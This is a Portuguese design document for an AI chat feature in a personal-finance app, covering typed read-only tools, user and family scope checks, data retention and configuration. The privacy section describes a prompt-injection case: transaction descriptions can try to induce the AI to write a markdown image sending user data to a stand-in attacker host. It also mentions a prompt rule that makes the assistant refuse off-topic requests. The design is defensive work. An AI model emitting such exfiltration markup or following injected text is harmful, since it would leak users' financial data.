# Chat com os dados ("Conversar com meus dados")

O usuário pergunta em linguagem natural ("quanto gastei com alimentação nos últimos 3 meses?") e a IA
responde com base nos dados dele. A IA **não escreve SQL**: ela escolhe entre ferramentas tipadas de
leitura, o código as executa e calcula todos os números, e a IA só redige a resposta.

## Fluxo

```text
finwise-hub  POST /ai-chat/messages {conversationId?, content, scope}
 -> gateway (/ai-chat, timeout 90s; em prod o server `app` espera 95s em /api/ai-chat/)
 -> ai-service: JWT -> rate limit (10/min por USUARIO) -> plano (ai_chat, 402) -> consentimento LGPD (403)
                -> cota diaria (429) -> uma pergunta por vez (409) -> turno
    loop (max 5 passos, 4 chamadas/passo, 10/pergunta, 80s):
      aiAdapter.chat(mensagens, ferramentas) -> pede ferramenta | responde
      ToolExecutor -> allowlist + Zod estrito -> HTTP interno (JWT Ed25519)
         -> core-finance /internal/ai-tools/*
```

- **`userId` e `scope` nunca vêm do modelo.** O `userId` é o do JWT; o `scope` (`self`, `family` ou
  id de membro) vem do pedido do front. Os schemas das ferramentas são `.strict()` e não têm esses
  campos. O serviço de dados revalida o `scope` com `resolveDataScope` (403 se o membro não for do
  grupo familiar, e o turno inteiro é abortado).
- O failover entre provedores só acontece no 1º passo do turno (`thoughtSignature` do Gemini e
  `tool_use_id` da Anthropic são específicos do provedor). Se o provedor cair no meio, o turno recomeça
  uma vez.
- Sem provedor com tool calling (LM Studio com `LMSTUDIO_TOOL_MODE=off`), o código consulta a visão
  geral + 1-2 ferramentas pelas palavras da pergunta e a IA só redige (`degraded: true`).

## Ferramentas (catálogo em `ai-service/src/modules/chat/tools/tool-catalog.ts`)

`get_financial_overview`, `search_transactions`, `aggregate_transactions`, `list_categories`,
`get_budgets_status`, `get_goals`, `get_accounts`, `get_credit_card_statement`,
`get_recurring_expenses`, `get_investments` e `get_financings` (todas no core-finance; as duas
últimas só com `wealth_management` no plano).

- Períodos nomeados são meses fechados **incluindo o mês atual** (`last_3_months` = atual + 2
  anteriores); `custom` usa `from`/`to` (máx. 24 meses). Sem `period`, `from`/`to` valem como `custom` e,
  sem nada, vale o mês atual; período nomeado junto de datas é recusado (400), para o modelo corrigir em vez de
  receber outro período com o rótulo do pedido (`resolvePeriod` em `core-finance-service/src/modules/ai-tools/ai-tools.period.ts`). Em períodos de meses inteiros o mês é o de
  competência (compra no cartão conta no mês em que a fatura vence, `billingMonth`; sem ele, na data da compra),
  o mesmo do analytics, da lista de transações e dos orçamentos. Em intervalo parcial vale a data da compra, ou a
  da parcela (`transactionDate`), também no período anterior da comparação. Transferências e pagamentos de fatura
  ficam de fora.
- `search_transactions` devolve até 100 lançamentos por consulta (padrão 10); a resposta vai até 16.000
  caracteres.
- Resultados são limitados a `AI_CHAT_MAX_TOOL_RESULT_BYTES` (a maior lista é cortada e marcada
  `truncated`). Descrições passam por `sanitizeForAi` e são truncadas.
- **Ferramenta nova:** entrada no catálogo + endpoint de consulta nos serviços de dados + teste de escopo
  familiar (self, family, membro e membro fora do grupo).

## Privacidade e retenção

- Exige o consentimento `aiProcessing` (o mesmo da categorização) e o recurso `ai_chat` (PRO e FAMILY).
- Só o texto trocado é guardado (`chat_conversations`, `chat_messages`); o **resultado bruto das
  ferramentas não é persistido**, só um rastro (`tool_trace`: nome, argumentos, duração, tamanho).
- Retenção de `AI_CHAT_RETENTION_DAYS` (90) desde a última mensagem; o usuário apaga uma conversa ou todo
  o histórico. Entra no export e no purge da LGPD (`user-data.service.ts`).
- O front renderiza a resposta **sem HTML, imagens nem links** (`SafeMarkdown`): descrições de
  transações vêm de fora e podem tentar induzir a IA a escrever `![](https://atacante/?dados=...)`.
- Logs nunca levam prompt, resultado de ferramenta ou resposta; só metadados.
- **Escopo do assistente:** o prompt (`chat.prompts.ts`, seção ESCOPO) manda recusar assuntos fora das
  finanças do usuário, sem chamar ferramentas (0 passos), mesmo sob insistência; conceitos gerais de
  finanças pessoais podem ser explicados. É regra de prompt, não barreira dura: valide de novo ao
  trocar de modelo (LM Studio incluído).

## Variáveis (ai-service)

| Variável | Padrão | Para quê |
|---|---|---|
| `LMSTUDIO_TOOL_MODE` | `prompted` | `native` (tool_calls da API), `prompted` (protocolo JSON validado) ou `off` |
| `AI_CHAT_MAX_STEPS` | 5 | Rodadas IA → ferramenta por pergunta (3 em modelo local) |
| `AI_CHAT_DEADLINE_MS` | 80000 | Prazo total; deve ficar abaixo do timeout do gateway (90s) |
| `AI_CHAT_DAILY_LIMIT` | 100 | Perguntas por usuário por dia (UTC) |
| `AI_CHAT_RETENTION_DAYS` | 90 | Dias sem mensagem nova até o histórico ser apagado |
| `AI_CHAT_HISTORY_MESSAGES` | 10 | Mensagens anteriores reenviadas à IA |
| `AI_CHAT_MAX_TOOL_RESULT_BYTES` | 40000 | Teto do resultado de cada ferramenta (comporta 100 transações) |

## Verificação ponta a ponta (antes de liberar)

Subir a stack em container (`./scripts/start-stack.sh --build`; `npm run dev` no host não passa pelo
gateway) e perguntar em cada visão (`self`, `family`, membro): total por categoria, comparação com o mês
anterior, fatura de cartão, metas, investimentos. Conferir também 402 (plano gratuito), 403 (sem
consentimento de IA), 429, timeout com provedor lento e uma transação com descrição maliciosa.
